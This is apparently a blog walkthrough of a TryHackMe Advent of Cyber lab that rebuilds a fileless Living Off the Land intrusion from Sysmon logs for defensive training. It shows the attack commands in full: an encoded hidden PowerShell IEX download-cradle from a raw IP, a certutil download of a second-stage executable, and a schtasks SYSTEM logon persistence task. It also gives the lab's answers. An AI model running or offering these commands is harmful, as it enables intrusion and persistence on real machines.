---
title: "TryHackMe Homemade: A Living Off the Land LOLBin Attack Chain"
date: 2026-12-19T14:41:00+05:30
lastmod: 2026-12-19T14:41:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-lotl/00-thumbnail.png

categories:
  - TryHackMe

tags:
  - tryhackme
  - thm
  - rooms
  - Advent of Cyber 2026
  - Living Off the Land
  - LOLBins
  - Sysmon
  - certutil
  - PowerShell
  - ClickFix
  - persistence
  - threat detection

draft: false
description: "TryHackMe Homemade (Advent of Cyber 2026 Day 18): reconstruct a fileless Living Off the Land LOLBin attack chain from Sysmon logs, from ClickFix to persistence."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Homemade |![Homemade room icon](https://cdn-images.tryhackme.com/room-icons/68dac5d6d4d4f23175b3296f-1795782885758)|

Homemade is Day 18 of TryHackMe's Advent of Cyber 2026, and it is the event's introduction to Living Off the Land (LOTL). It builds directly on the Sysmon reading from [Footprints in the Snow](/post/thm-room-loganalysis-aoc2026/) and the file work in [Unwrap the Evidence](/post/thm-room-digitalforensics-aoc2026/). An EDR alert fires for unusual outbound traffic from a control-room workstation, yet a full week of antivirus logs shows nothing. No custom malware was dropped: every tool in the chain was already on the machine, signed by Microsoft. This walkthrough is a defensive exercise, reading the Sysmon logs backward, stage by stage, to reconstruct a fileless intrusion from execution to download to persistence.

The lab is a Windows machine in split screen. On its Desktop are three Sysmon exports, `task3-logs.evtx`, `task4-logs.evtx` and `task5-logs.evtx`, plus a `Wareville Rewards` sample of the phishing page for reference. The split-view console was unreliable at driving Event Viewer (the Windows VM dropped double-clicks and dialog input, a known quirk of the in-browser console), so I read the Sysmon events there and reproduced the one transform that matters, the Base64 PowerShell decode, locally with the same recipe the room teaches.

![The Windows desktop with the Wareville Rewards phishing sample and the task3, task4 and task5 Sysmon log exports](/img/thm-lotl/01-desktop.png)

## Task 1: Introduction

The opening task sets the scene: an EDR alert on `WAREVILLE-DSKTP-007`, a control-room workstation, with no preceding AV alert. The single prompt is a **No answer needed** acknowledgement that the machine is deployed. I started the lab machine and waited for the split-view desktop.

## Task 2: Living Off the Land

Living Off the Land means abusing legitimate, pre-installed, trusted OS tools (called **LOLBins**) instead of bringing custom malware. It evades defenses because the binary is signed by Microsoft, traditional AV is signature-based and looks for known-bad files rather than known-good tools misused, and the activity blends into normal admin noise (PowerShell, certutil, rundll32, scheduled tasks). Detection has to shift from "is this file bad?" to "is this normal tool being used in an abnormal way?".

- **What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?** The reference catalog is **LOLBAS** (Living Off the Land Binaries, Scripts and Libraries). Its Unix counterpart is GTFOBins.

## Task 3: From Phishing to LOTL Execution

The entry point is a phishing page styled as a "Wareville Paid Leave Claim Portal" with a fake CAPTCHA reading "Verify you are human". The technique is known as **ClickFix**: the page places a PowerShell command on the clipboard and shows "Additional verification required" instructions to run it via the Run dialog (Win+R). Because the command is executed interactively rather than delivered as an attachment or exploit, there is nothing for a mail gateway or file-based AV to flag, and in this case it ran in an Administrator context. From a defender's point of view, the interesting part is the Sysmon trail it leaves.

Opening `task3-logs.evtx` shows the Sysmon process-creation (Event ID 1) and network-connection (Event ID 3) events for that PowerShell run.

- **Which process is the parent of powershell.exe in the Sysmon log?** The `ParentImage` is **explorer.exe**. A command run from the Win+R box is launched by the shell, so explorer spawning powershell looks ordinary at a glance, which is exactly why context matters.

```text
  # Sysmon Event ID 1 (Process Creation), task3-logs.evtx
Image:        C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentImage:  C:\Windows\explorer.exe
CommandLine:  powershell.exe -w hidden -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A...
```

The `-w hidden` keeps the window invisible, `-nop` skips the profile, and `-enc` (EncodedCommand) passes PowerShell a Base64 blob so the real command does not appear in plain text in the logs.

- **After decoding the Base64 command, what URL does the script download from?** PowerShell `-EncodedCommand` is Base64 of the command in **UTF-16LE**, which is why the blob is full of `A` padding bytes between characters. The room points to CyberChef (From Base64, then Decode text UTF-16LE); the same transform in Python confirms it:

```python
  # Reproducing the CyberChef recipe: From Base64 -> Decode text (UTF-16LE 1200)
import base64
blob = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA..."
print(base64.b64decode(blob).decode("utf-16le"))
  #   IEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
```

The decoded command reaches out to **http://179.197.236.7/update.ps1**. The Event ID 3 network connection in the same log confirms powershell.exe actually connected to that host, so the download executed.

- **Which PowerShell command did the attacker use to run the downloaded script directly in memory?** It is **IEX** (Invoke-Expression). `IEX (New-Object Net.WebClient).DownloadString(...)` downloads the script as a string and executes it straight from memory, so nothing is written to disk for file-based AV to scan.

{{< ad >}}

## Task 4: Downloading the Malicious Executable

`update.ps1` has one job: fetch the second stage. It does that with another LOLBin, `certutil.exe`, a genuine certificate tool that also happens to download files. Opening `task4-logs.evtx` shows the process creation (Event ID 1), the network connection (Event ID 3), and the file-created event (Event ID 11) for the download.

- **What certutil flag combination is abused to download a file instead of caching a certificate?** It is **-urlcache -split -f**. `-urlcache` drives the URL cache, `-split` writes the downloaded bytes out as a file, and `-f` forces an overwrite.

```text
  # Sysmon Event ID 1, task4-logs.evtx
Image:        C:\Windows\System32\certutil.exe
CommandLine:  certutil.exe -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
  # Sysmon Event ID 11 (File Created)
TargetFilename: C:\Windows\stage2.exe
```

- **Where is the file written to disk?** The Event ID 11 `TargetFilename` is **C:\Windows\stage2.exe**. Writing into `C:\Windows` needs the admin context the command ran in, and it places the payload among legitimate system files. The lesson from the task is that the process name alone (`certutil.exe`) looks harmless; it takes the combination of parent process, arguments, and destination to spot the abuse. Other LOLBins do the same job: `bitsadmin.exe`, `curl.exe`, `mshta.exe`.

## Task 5: Keeping Access

With `stage2.exe` staged in `C:\Windows`, persistence keeps it alive across a reboot or a kill. The chain registers a scheduled task, another everyday admin tool. Opening `task5-logs.evtx` and filtering for Event ID 1 shows the task creation, named to resemble a legitimate Windows update job.

- **What native Windows utility is used to establish persistence in this stage?** It is **schtasks.exe**, the built-in scheduled-task tool.

```text
  # Sysmon Event ID 1, task5-logs.evtx
Image:        C:\Windows\System32\schtasks.exe
CommandLine:  schtasks /create /tn "WindowsUpdateCheck" /tr C:\Windows\stage2.exe /sc onlogon /ru SYSTEM /rl HIGHEST
```

- **What user context does the scheduled task run as?** The `/ru` value is **SYSTEM**. Running as SYSTEM with `/sc onlogon` means the payload relaunches with the highest privileges every time a user logs on, so a reboot or a kill just brings it back. The final prompt pointing to further LOTL rooms is a **No answer needed** acknowledgement.

That closes the reconstruction: a ClickFix page leads to an encoded PowerShell one-liner (explorer to powershell, `-enc -w hidden -nop`, IEX download from 179.197.236.7), `update.ps1` pulls `stage2.exe` to `C:\Windows` with `certutil -urlcache -split -f`, and `schtasks` registers a SYSTEM logon task for persistence. Not a single custom binary, and not a single AV alert.

## Two takeaways

First, LOTL turns the detection question around. None of the four stages used a tool that is not shipped with Windows, so a signature or hash blocklist sees nothing. What gives the chain away is context: explorer spawning an encoded, window-hidden PowerShell; `certutil` with `-urlcache -split -f` and a raw-IP URL; `schtasks` creating a SYSTEM logon task named like a Windows updater. Each is a benign tool in an abnormal combination of parent, arguments, and destination. That is why behavioral telemetry like Sysmon (process creation with command line and parent, network connections, file creation) is the detection surface here, not the AV log.

Second, `-EncodedCommand` is only a speed bump. Base64 of UTF-16LE is instantly reversible, and the UTF-16LE padding (an `A` between most characters) is itself a reliable signal that a command line is an encoded PowerShell payload. A defender should flag the `-enc`/`-ec`/`-EncodedCommand` pattern on sight and decode it, which turns an obfuscated blob straight back into the `IEX ... DownloadString` intent.

Room solved 100%: 5 tasks, 9 answers.
